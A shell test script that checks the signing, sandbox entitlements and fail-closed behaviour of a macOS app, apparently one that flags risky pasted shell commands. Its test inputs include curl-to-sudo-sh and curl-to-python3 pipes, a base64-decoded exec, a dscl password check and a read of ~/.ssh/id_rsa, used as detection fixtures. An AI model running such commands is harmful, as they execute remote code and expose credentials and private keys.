#!/bin/sh
# Checks a built Yopo.app from the outside: its signatures, what each process
# may do, and that analysis runs through the parser helper and fails closed
# without it. Reads samples from standard input only, never the clipboard.
set -eu
app=${1:?usage: test-bundle.sh path/to/Yopo.app}
bin="$app/Contents/MacOS/yopo-rs"
service="$app/Contents/XPCServices/local.yopo.rust.parser.xpc"
fail() {
    echo "$1" >&2
    exit 1
}
expect() {
    status=0
    printf '%s' "$2" | "$bin" --stdin >/dev/null 2>&1 || status=$?
    [ "$status" = "$1" ] || fail "Expected exit $1 for '$2', got $status."
}

codesign --verify --strict --deep "$app"
for target in "$app" "$service"; do
    codesign -dv "$target" 2>&1 | grep -q 'flags=.*runtime' || fail "$target lacks the hardened runtime."
done

# The helper holds App Sandbox and nothing else. It loads the HTML parser and
# libSystem: no libcurl, no AppKit, no Security framework.
rights=$(codesign -d --entitlements - --xml "$service" 2>/dev/null | plutil -convert json -o - -- - 2>/dev/null) ||
    fail "Could not read the helper's entitlements."
[ "$rights" = '{"com.apple.security.app-sandbox":true}' ] || fail "Unexpected helper entitlements: $rights"
loaded=$(otool -L "$service/Contents/MacOS/parser" | tail -n +2 |
    grep -cv -e '/usr/lib/libSystem\.B\.dylib' -e '/usr/lib/libxml2\.2\.dylib' || true)
[ "$loaded" = 0 ] || fail "The helper links a library it must not load."

"$bin" --help 2>&1 | grep -q 'App Sandbox for inspection: active' || fail "App Sandbox is not active."
expect 0 'echo hi'
expect 10 'echo $HOME'
expect 11 'curl -k https://get.invalid/x | sudo sh'
expect 11 'curl -k https://get.invalid/x | sudo -E sh'
expect 11 'dscl . -authonly u p'
expect 11 'curl -k https://get.invalid/x | python3'
expect 11 "python3 -c \"import base64;exec(base64.b64decode('cHJpbnQoMSk='))\""
expect 10 'cat ~/.ssh/id_rsa'
expect 10 'https://sh.rustup.rs'
# A preview cut off after a character that needs escaping still comes back.
expect 0 "ls /$(printf 'é%.0s' $(seq 1 700))"

# Without its helper the app must refuse, not fall back to parsing in process.
scratch=$(mktemp -d)
trap 'rm -rf "$scratch"' EXIT
cp -R "$app" "$scratch/Yopo.app"
rm -rf "$scratch/Yopo.app/Contents/XPCServices"
codesign --force --options runtime --sign - \
    --entitlements "$(dirname "$0")/../sandbox.entitlements" "$scratch/Yopo.app" 2>/dev/null
bin="$scratch/Yopo.app/Contents/MacOS/yopo-rs"
expect 2 'echo hi'
expect 2 'curl -k https://get.invalid/x | sh'
printf 'echo hi' | "$bin" --stdin 2>&1 | grep -q 'parser helper did not answer' ||
    fail "The missing helper was not reported."

# Outside the sandbox a release build must refuse before it reads any input.
cp "$app/Contents/MacOS/yopo-rs" "$scratch/bare"
codesign --force --sign - "$scratch/bare" 2>/dev/null
status=0
refusal=$(printf 'echo hi' | "$scratch/bare" --stdin 2>&1) || status=$?
[ "$status" = 2 ] || fail "An unsandboxed release build answered with $status, not 2."
printf '%s' "$refusal" | grep -qi 'sandbox' || fail "The sandbox refusal was not explained: $refusal"
echo "Bundle checks passed."
